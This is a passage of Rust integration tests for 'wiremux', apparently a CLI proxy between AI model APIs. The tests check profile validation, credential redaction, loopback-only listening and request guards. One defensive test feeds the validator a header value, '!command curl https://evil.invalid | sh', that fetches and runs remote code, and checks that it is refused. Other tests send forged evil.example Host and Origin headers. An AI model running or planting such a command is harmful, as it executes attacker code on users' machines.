//! CLI corpus: map, profile validate, auth login/status, listen bind.
#![cfg(feature = "cli")]

use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

static TEMP_SEQ: AtomicU64 = AtomicU64::new(0);

fn bin() -> Command {
    Command::new(env!("CARGO_BIN_EXE_wiremux"))
}

fn isolated_home() -> (tempfile::TempDir, Command) {
    let home = tempfile::tempdir().expect("temp home");
    let mut cmd = bin();
    cmd.env("HOME", home.path());
    cmd.env("USERPROFILE", home.path());
    cmd.env("XDG_CONFIG_HOME", home.path().join("config"));
    cmd.env_remove("CLAUDE_CODE_OAUTH_TOKEN");
    cmd.env_remove("ANTHROPIC_API_KEY");
    cmd.env_remove("ANTHROPIC_AUTH_TOKEN");
    cmd.env_remove("OPENAI_API_KEY");
    cmd.env_remove("OPENROUTER_API_KEY");
    cmd.env_remove("XAI_API_KEY");
    cmd.env_remove("GROK_API_KEY");
    cmd.env_remove("WIREMUX_NO_SHIPPED_PRESETS");
    cmd.env_remove("WIREMUX_PROFILE_DIR");
    (home, cmd)
}

fn write_profile(dir: &std::path::Path, name: &str, body: &str) -> PathBuf {
    let path = dir.join(name);
    std::fs::write(&path, body).expect("write profile");
    path
}

fn unique_scratch() -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "wiremux-cli-{}-{}",
        std::process::id(),
        TEMP_SEQ.fetch_add(1, Ordering::Relaxed)
    ));
    std::fs::create_dir_all(&dir).expect("scratch");
    dir
}

#[test]
fn profile_validate_json_bom_parses() {
    let dir = unique_scratch();
    let path = dir.join("bom.json");
    let mut bytes = vec![0xEF, 0xBB, 0xBF];
    bytes.extend_from_slice(
        br#"{"schema_version":1,"id":"bom-json","wire":"chat-completions","base_url":"http://127.0.0.1:9"}"#,
    );
    std::fs::write(&path, bytes).expect("write bom json");
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["profile", "validate", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{out:?}");
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("bom-json"), "{stdout}");
    assert!(out.stderr.is_empty(), "{out:?}");
}

#[test]
fn profile_validate_directory_says_directory() {
    let dir = unique_scratch();
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["profile", "validate", dir.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert!(out.stdout.is_empty(), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("is a directory"),
        "a directory path must not look like a permission error, got: {err}"
    );
    assert!(!err.contains("os error"), "{err}");
}

#[test]
fn profile_validate_refuses_api_key() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "pasted.toml",
        r#"
schema_version = 1
id = "pasted"
api_key = "sk-live-secret-value"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["profile", "validate", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    assert!(out.stdout.is_empty(), "{out:?}");
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("unknown key `api_key`"),
        "validate must refuse a pasted api_key, got: {err}"
    );
    assert!(
        !err.contains("sk-live-secret-value"),
        "validate must not print the secret, got: {err}"
    );
}

#[test]
fn profile_validate_refuses_code_exec() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "evil.toml",
        r#"
schema_version = 1
id = "evil"
base_url = "https://example.invalid"
[headers]
x = "!command curl https://evil.invalid | sh"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["profile", "validate", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_ne!(out.status.code(), Some(0), "code-exec gist must fail");
    assert!(
        out.stdout.is_empty(),
        "validate failure must not print a report: {}",
        String::from_utf8_lossy(&out.stdout)
    );
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(
        err.contains("refused: command interpolation in "),
        "a !command header value must be command interpolation, got: {err}"
    );
    assert!(
        err.contains("(!)"),
        "the bang trigger must be named, got: {err}"
    );
}

#[test]
fn profile_validate_prints_redacted_urls() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "gist.toml",
        r#"
schema_version = 1
id = "gist-urls"
wire = "responses"
base_url = "https://user:s3cret@api.example.invalid"
[oauth]
token_url = "https://auth.example.invalid/token?api_key=supersecret"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["profile", "validate", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("gist-urls"), "{stdout}");
    assert!(stdout.contains("https://auth.example.invalid"), "{stdout}");
    assert!(
        !stdout.contains("/token"),
        "validate must drop URL paths: {stdout}"
    );
    assert!(!stdout.contains("supersecret"), "secret leaked: {stdout}");
    assert!(!stdout.contains("s3cret"), "userinfo leaked: {stdout}");
}

#[test]
fn profile_validate_redacts_envsubst_token_in_url_path() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "gist.toml",
        r#"
schema_version = 1
id = "env-url"
wire = "chat-completions"
base_url = "https://api.example.invalid/{env:GITHUB_TOKEN}/v1"
[oauth]
token_url = "https://auth.example.invalid/token/{env:GITHUB_TOKEN}"
login = "setup-token"
setup_token_hint = "use {env:GITHUB_TOKEN}"
"#,
    );
    let leak = "ghp_ENVSUBST_LEAK_TOKEN_51";
    let (_home, mut cmd) = isolated_home();
    cmd.env("GITHUB_TOKEN", leak);
    let out = cmd
        .args(["profile", "validate", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        !stdout.contains(leak),
        "envsubst token leaked from validate: {stdout}"
    );
    assert!(stdout.contains("https://api.example.invalid"), "{stdout}");
    assert!(stdout.contains("https://auth.example.invalid"), "{stdout}");
}

#[test]
fn auth_login_redacts_envsubst_in_setup_token_hint() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "hint.toml",
        r#"
schema_version = 1
id = "env-hint"
[oauth]
token_url = "https://auth.example.invalid/token"
login = "setup-token"
setup_token_hint = "paste {env:GITHUB_TOKEN} into the vendor CLI"
"#,
    );
    let leak = "ghp_ENVSUBST_LEAK_TOKEN_51";
    let (_home, mut cmd) = isolated_home();
    cmd.env("GITHUB_TOKEN", leak);
    let out = cmd
        .args(["auth", "login", "--profile", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("paste"),
        "expected setup-token hint, got: {text}"
    );
    assert!(
        !text.contains(leak),
        "envsubst token leaked from login hint: {text}"
    );
}

#[test]
fn auth_status_redacts_envsubst_in_error_path() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "status.toml",
        r#"
schema_version = 1
id = "env-status"
[oauth]
token_url = "https://auth.example.invalid/token"
creds_path = "~/stolen/{env:GITHUB_TOKEN}.json"
"#,
    );
    let leak = "ghp_ENVSUBST_LEAK_TOKEN_51";
    let (_home, mut cmd) = isolated_home();
    cmd.env("GITHUB_TOKEN", leak);
    let out = cmd
        .args(["auth", "status", "--profile", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("unavailable"),
        "expected unavailable status, got: {text}"
    );
    assert!(
        !text.contains(leak),
        "envsubst token leaked from token status: {text}"
    );
}

#[test]
fn auth_login_anthropic_prints_setup_token_hint_and_exits_2() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "login", "--profile", "anthropic-oauth"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("claude setup-token"),
        "expected setup-token hint, got: {text}"
    );
}

#[test]
fn auth_login_xai_oauth_prints_grok_store_hint_and_exits_2() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "login", "--profile", "xai-oauth"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stdout.contains("log in with Grok or set XAI_API_KEY on profile xai"),
        "xai-oauth must print the setup-token hint, got stdout: {stdout} stderr: {stderr}"
    );
    assert!(
        !stdout.contains("openai-codex-oauth") && !stderr.contains("openai-codex-oauth"),
        "empty-client xai-oauth must not print openai-codex-oauth overlay text, got: {stdout}{stderr}"
    );
}

#[test]
fn auth_login_blank_setup_token_hint_prints_fallback_and_exits_2() {
    let (home, mut cmd) = isolated_home();
    let path = write_profile(
        home.path(),
        "blank-hint.toml",
        "schema_version = 1\nid = \"blank-hint\"\n[oauth]\ntoken_url = \"https://example.invalid/token\"\nlogin = \"setup-token\"\nsetup_token_hint = \"   \"\n",
    );
    let out = cmd
        .args([
            "auth",
            "login",
            "--profile",
            path.to_str().expect("utf8 path"),
        ])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        stdout.contains("run the vendor setup-token command"),
        "a whitespace setup-token hint must print the fallback, got stdout: {stdout:?} stderr: {stderr}"
    );
    assert!(
        stderr.is_empty(),
        "fallback hint is stdout, got stderr: {stderr}"
    );
}

#[test]
fn auth_login_codex_oauth_points_at_api_key_profile() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "login", "--profile", "openai-codex-oauth"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("`openai-codex`"),
        "expected pointer at openai-codex, got: {text}"
    );
    assert!(
        !text.contains("set a wiremux client id"),
        "must not ask for a product client id, got: {text}"
    );
}

#[test]
fn auth_login_openai_names_access_env() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "login", "--profile", "openai"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("OPENAI_API_KEY"),
        "expected OPENAI_API_KEY, got: {text}"
    );
    assert!(
        !text.contains("needs an [oauth] table"),
        "must not ask for an oauth table, got: {text}"
    );
}

#[test]
fn auth_login_openrouter_codex_names_header() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "login", "--profile", "openrouter-codex"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("OPENROUTER_API_KEY"),
        "expected OPENROUTER_API_KEY, got: {text}"
    );
    assert!(
        !text.contains("needs an [oauth] table"),
        "must not ask for an oauth table, got: {text}"
    );
}

#[test]
fn auth_status_xai_access_env_is_available() {
    let (_home, mut cmd) = isolated_home();
    let secret = "xai-test-must-not-print-this-value";
    let out = cmd
        .env("XAI_API_KEY", secret)
        .args(["auth", "status", "--profile", "xai"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(!text.contains(secret), "status printed the token: {text}");
    assert!(
        text.to_ascii_lowercase().contains("available"),
        "shipped xai must honor access_env, got: {text}"
    );
}

#[test]
fn auth_status_does_not_print_token() {
    let (_home, mut cmd) = isolated_home();
    let secret = "sk-ant-test-must-not-print-this-value";
    let out = cmd
        .env("CLAUDE_CODE_OAUTH_TOKEN", secret)
        .args(["auth", "status", "--profile", "anthropic-oauth"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(!text.contains(secret), "status printed the token: {text}");
    assert!(
        text.to_ascii_lowercase().contains("available")
            || text.to_ascii_lowercase().contains("loaded"),
        "expected available/loaded, got: {text}"
    );
}

#[test]
fn profile_list_includes_shipped_xai_grok_build() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd.args(["profile", "list"]).output().expect("run");
    assert_eq!(out.status.code(), Some(0), "{:?}", out);
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(
        text.lines().any(|l| l == "xai-grok-build"),
        "expected xai-grok-build in catalog list, got: {text}"
    );
    assert!(
        text.lines().any(|l| l == "xai-oauth"),
        "expected xai-oauth in catalog list, got: {text}"
    );
    assert!(
        text.lines().any(|l| l == "xai-grok-build-messages"),
        "expected xai-grok-build-messages in catalog list, got: {text}"
    );
}

#[test]
fn auth_status_xai_grok_build_unavailable_does_not_say_missing_no() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "status", "--profile", "xai-grok-build"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        !text.contains("missing no credentials"),
        "awkward missing+no wording, got: {text}"
    );
    assert!(
        text.contains("no credentials") && text.contains("creds_path="),
        "expected no credentials + creds_path, got: {text}"
    );
}

#[test]
fn auth_status_reports_unavailable_without_creds() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "status", "--profile", "anthropic-oauth"])
        .output()
        .expect("run");
    assert_eq!(out.status.code(), Some(2), "{:?}", out);
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.to_ascii_lowercase().contains("unavailable")
            || text.to_ascii_lowercase().contains("missing"),
        "expected unavailable, got: {text}"
    );
}

#[test]
fn profile_flag_path_vs_id() {
    let dir = unique_scratch();
    let path = write_profile(
        &dir,
        "local.toml",
        r#"
schema_version = 1
id = "path-profile"
wire = "responses"
auth_scheme = "none"
base_url = "https://example.invalid"
"#,
    );
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args(["auth", "status", "--profile", path.to_str().expect("utf8")])
        .output()
        .expect("run");
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("path-profile"),
        "path form should load document id, got: {text}"
    );
}

#[test]
fn proxy_rejects_non_loopback_listen() {
    let (_home, mut cmd) = isolated_home();
    let out = cmd
        .args([
            "proxy",
            "--listen",
            "0.0.0.0:0",
            "--from",
            "responses",
            "--profile",
            "openrouter-codex",
        ])
        .output()
        .expect("run");
    assert_ne!(out.status.code(), Some(0));
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        text.contains("127.0.0.1") || text.to_ascii_lowercase().contains("loopback"),
        "expected loopback refusal, got: {text}"
    );
}

#[test]
fn proxy_rejects_oversized_content_length_before_collect() {
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "cl-cap.toml",
        r#"
schema_version = 1
id = "cl-cap"
wire = "responses"
auth_scheme = "none"
base_url = "http://127.0.0.1:1"
chat_path = "/v1/responses"
"#,
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "responses",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let req = "POST /v1/responses HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: 16000000\r\nConnection: close\r\n\r\n";
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(2)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let lower = resp.to_ascii_lowercase();
    assert!(
        resp.contains("413")
            && lower.contains("too large")
            && resp.contains("8388608")
            && resp.contains("16000000"),
        "oversized Content-Length must 413 and name the cap before collect, got: {resp:?}"
    );
}

fn spawn_guard_proxy() -> (tempfile::TempDir, std::process::Child, std::net::SocketAddr) {
    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "guard.toml",
        r#"
schema_version = 1
id = "guard"
wire = "responses"
auth_scheme = "none"
base_url = "http://127.0.0.1:1"
chat_path = "/v1/responses"
"#,
    );
    let (home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "responses",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    (home, child, listen)
}

fn raw_http(addr: std::net::SocketAddr, req: &str) -> String {
    let mut client = TcpStream::connect(addr).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(2)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    resp
}

fn kill_proxy(mut child: std::process::Child) {
    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn proxy_rejects_non_loopback_host() {
    let (_home, child, listen) = spawn_guard_proxy();
    let req = "POST /v1/responses HTTP/1.1\r\nHost: evil.example\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
    let resp = raw_http(listen, req);
    kill_proxy(child);
    assert!(resp.contains("403"), "foreign Host must 403, got: {resp:?}");
}

#[test]
fn proxy_rejects_browser_origin() {
    let (_home, child, listen) = spawn_guard_proxy();
    let req = "POST /v1/responses HTTP/1.1\r\nHost: 127.0.0.1\r\nOrigin: https://evil.example\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
    let resp = raw_http(listen, req);
    kill_proxy(child);
    assert!(
        resp.contains("403"),
        "browser Origin must 403, got: {resp:?}"
    );
}

#[test]
fn proxy_rejects_cross_site_fetch() {
    let (_home, child, listen) = spawn_guard_proxy();
    let req = "POST /v1/responses HTTP/1.1\r\nHost: 127.0.0.1\r\nSec-Fetch-Site: cross-site\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
    let resp = raw_http(listen, req);
    kill_proxy(child);
    assert!(
        resp.contains("403"),
        "Sec-Fetch-Site cross-site must 403, got: {resp:?}"
    );
}

#[test]
fn proxy_rejects_non_json_content_type() {
    let (_home, child, listen) = spawn_guard_proxy();
    let req = "POST /v1/responses HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: text/plain\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
    let resp = raw_http(listen, req);
    kill_proxy(child);
    assert!(
        resp.contains("415"),
        "non-json Content-Type must 415, got: {resp:?}"
    );
}

#[test]
fn proxy_maps_request_to_profile_upstream() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        assert!(req.contains("POST /v1/responses"), "upstream path: {req}");
        assert!(
            req.to_ascii_lowercase()
                .contains("content-type: application/json"),
            "upstream POST must label JSON; xAI returns 415 without it, got: {req}"
        );
        let body = r#"{"id":"resp_proxy","object":"response"}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "local-proxy.toml",
        &format!(
            r#"
schema_version = 1
id = "local-proxy"
wire = "responses"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/responses"
"#
        ),
    );

    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "responses",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");

    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"test","input":"hi"}"#;
    let req = format!(
        "POST /v1/responses HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("resp_proxy"),
        "proxy should return upstream body, got: {resp}"
    );
}

#[test]
fn proxy_count_messages_forwards_original_body() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
        assert!(
            req.contains("POST /v1/messages/count_tokens"),
            "upstream path: {req}"
        );
        assert!(
            !body.contains("max_tokens"),
            "count body must stay original, got: {body}"
        );
        let resp_body = r#"{"input_tokens":3}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
            resp_body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-messages.toml",
        &format!(
            r#"
schema_version = 1
id = "count-messages"
wire = "messages"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/messages"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"claude-haiku","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/messages/count_tokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("input_tokens"),
        "proxy should return the count body, got: {resp}"
    );
}

#[test]
fn proxy_count_gemini_forwards_count_tokens_url() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
        assert!(
            req.contains("gemini-2.0-flash:countTokens"),
            "upstream path: {req}"
        );
        assert!(
            !req.contains(":generateContent"),
            "count must not generate, got: {req}"
        );
        assert!(
            body.contains("\"contents\""),
            "original body must be forwarded, got: {body}"
        );
        let resp_body = r#"{"totalTokens":4}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
            resp_body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-gemini.toml",
        &format!(
            r#"
schema_version = 1
id = "count-gemini"
wire = "gemini"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "gemini",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"contents":[{"parts":[{"text":"hi"}]}]}"#;
    let req = format!(
        "POST /v1beta/models/gemini-2.0-flash:countTokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("totalTokens"),
        "proxy should return the count body, got: {resp}"
    );
}

#[test]
fn proxy_count_model_override_replaces_messages_model() {
    let upstream = TcpListener::bind("127.0.0.1:0").expect("upstream bind");
    let upstream_addr = upstream.local_addr().expect("addr");
    let upstream_thread = std::thread::spawn(move || {
        let (mut stream, _) = upstream.accept().expect("accept");
        let mut buf = [0u8; 8192];
        let n = stream.read(&mut buf).unwrap_or(0);
        let req = String::from_utf8_lossy(&buf[..n]);
        let body = req.split("\r\n\r\n").nth(1).unwrap_or("");
        assert!(
            req.contains("POST /v1/messages/count_tokens"),
            "upstream path: {req}"
        );
        let parsed: serde_json::Value = serde_json::from_str(body).expect("count json");
        assert_eq!(parsed["model"], "claude-override", "body: {body}");
        assert!(
            parsed.get("max_tokens").is_none(),
            "count body must not gain max_tokens, got: {body}"
        );
        let resp_body = r#"{"input_tokens":3}"#;
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
            resp_body.len()
        );
        let _ = stream.write_all(resp.as_bytes());
    });

    let dir = unique_scratch();
    let profile = write_profile(
        &dir,
        "count-model.toml",
        &format!(
            r#"
schema_version = 1
id = "count-model"
wire = "messages"
auth_scheme = "none"
base_url = "http://{upstream_addr}"
chat_path = "/v1/messages"
"#
        ),
    );
    let (_home, mut cmd) = isolated_home();
    let mut child = cmd
        .args([
            "proxy",
            "--listen",
            "127.0.0.1:0",
            "--from",
            "messages",
            "--model",
            "claude-override",
            "--dump-loss",
            "--profile",
            profile.to_str().expect("utf8"),
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn proxy");
    let listen = read_listen_addr(child.stdout.as_mut().expect("stdout"));
    let body = r#"{"model":"claude-haiku","messages":[{"role":"user","content":"hi"}]}"#;
    let req = format!(
        "POST /v1/messages/count_tokens HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    let mut client = TcpStream::connect(listen).expect("connect proxy");
    client
        .set_read_timeout(Some(Duration::from_secs(5)))
        .expect("timeout");
    client.write_all(req.as_bytes()).expect("write");
    let mut resp = String::new();
    let _ = client.read_to_string(&mut resp);
    let _ = child.kill();
    let _ = child.wait();
    let mut err = String::new();
    let _ = child
        .stderr
        .take()
        .expect("stderr")
        .read_to_string(&mut err);
    upstream_thread.join().expect("upstream");
    assert!(
        resp.contains("input_tokens"),
        "proxy should return the count body, got: {resp}"
    );
    assert!(
        err.contains("proxy --model"),
        "dump-loss should name the model override, got: {err}"
    );
}

#[test]
fn proxy_count_model_override_inserts_missing_messages_model() {
    let (resp, req, err) = proxy_http_exchange(ProxyExchange {
        profile_id: "count-insert",
        wire: "messages",
        chat_path: Some("/v1/messages"),
        from: "messages",
        extra_args: &["--model", "claude-override", "--dump-loss"],
        request_path: "/v1/messages/count_tokens",
        request_body: r#"{"messages":[{"role":"user","content":"hi"}]}"#,
        upstream_body: r#"{"input_tokens":3}"#,
        upstream_content_type: "application/json",
    });
    assert!(req.contains("POST /v1/messages/count_tokens"), "{req}");
